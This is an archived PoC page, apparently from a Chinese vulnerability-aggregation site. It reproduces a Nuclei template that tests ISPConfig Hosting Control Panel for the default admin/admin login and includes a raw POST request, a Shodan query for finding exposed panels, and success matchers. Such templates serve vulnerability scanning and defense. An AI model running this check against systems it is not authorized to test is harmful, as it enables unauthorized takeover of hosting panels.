---
title: 'ispconfig-hcp-default-login: ISPConfig Hosting Control Panel - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ispconfig
product: ISPConfig Hosting Control Panel
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ispconfig/ispconfig-hcp-default-login.yaml
biupoc_url: https://poc.biu.life/ti/pK5-sm8qCdemrL2FWoBkPj4eGv_HKMUQbQ9a20td2XC3D4MjQXggLeySesPJmuGOfY8mHqVUJj-Sqn68127MpfLVtJOFhB0h35oLBMgFSa53FqN5A3dXk0g
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/ispconfig/ispconfig-hcp-default-login.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.4
- https://forum.howtoforge.com/threads/ispconfig-user-and-password.619/
- https://www.ispconfig.org/
- https://github.com/servisys/ispconfig_setup/issues/273
- https://bobcares.com/blog/ispconfig-reset-admin-password/
- https://www.webune.com/forums/ispconfig-default-username-and-password.html
- https://www.ispconfig.org/ispconfig/online-demo/
- https://docs.ispconfig.org/users-and-clients/
- https://www.noiz.co.za/knowledgebase/5017/How-to-log-in-to-the-ISPConfig-control-panel-via-a-web-browser.html
---

# ispconfig-hcp-default-login: ISPConfig Hosting Control Panel - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pK5-sm8qCdemrL2FWoBkPj4eGv_HKMUQbQ9a20td2XC3D4MjQXggLeySesPJmuGOfY8mHqVUJj-Sqn68127MpfLVtJOFhB0h35oLBMgFSa53FqN5A3dXk0g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ISPConfig Hosting Control Panel
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ISPConfig Hosting Control Panel Default Password Vulnerability exposes systems to unauthorized access, compromising data integrity and security.

## PoC

```yaml
id: ispconfig-hcp-default-login

info:
  name: ISPConfig Hosting Control Panel - Default Login
  author: ritikchaddha
  severity: high
  description: |
    ISPConfig Hosting Control Panel Default Password Vulnerability exposes systems to unauthorized access, compromising data integrity and security.
  classification:
    cpe: cpe:2.3:a:ispconfig:ispconfig:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: ispconfig
    product: ispconfig
    shodan-query: title:"ISPConfig" http.favicon.hash:483383992
  tags: ispconfig,hsp,default-login,vuln

http:
  - raw:
      - |
        POST /content.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&passwort={{password}}&s_mod=login&s_pg=index

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'LOGIN_REDIRECT:dashboard/dashboard.php'

      - type: word
        part: header
        words:
          - 'Set-Cookie'

      - type: status
        status:
          - 200
# digest: 490a0046304402204e3c3f0579869b4ddc90fdecc3f3476f99951bdc909c5b71664a213ea03bc3bf02204f4a4ca71568cf3984e88f7deae47ba7ca70bb6c256470235b338ecac4f32c9c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ispconfig-hcp-default-login-ispconfig-hosting-control-panel-default-login.yaml`](../../pocs/2025/2025_ispconfig-hcp-default-login-ispconfig-hosting-control-panel-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/ispconfig/ispconfig-hcp-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/ispconfig/ispconfig-hcp-default-login.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.4
- https://forum.howtoforge.com/threads/ispconfig-user-and-password.619/
- https://www.ispconfig.org/
- https://github.com/servisys/ispconfig_setup/issues/273
- https://bobcares.com/blog/ispconfig-reset-admin-password/
- https://www.webune.com/forums/ispconfig-default-username-and-password.html
- https://www.ispconfig.org/ispconfig/online-demo/
- https://docs.ispconfig.org/users-and-clients/
- https://www.noiz.co.za/knowledgebase/5017/How-to-log-in-to-the-ISPConfig-control-panel-via-a-web-browser.html
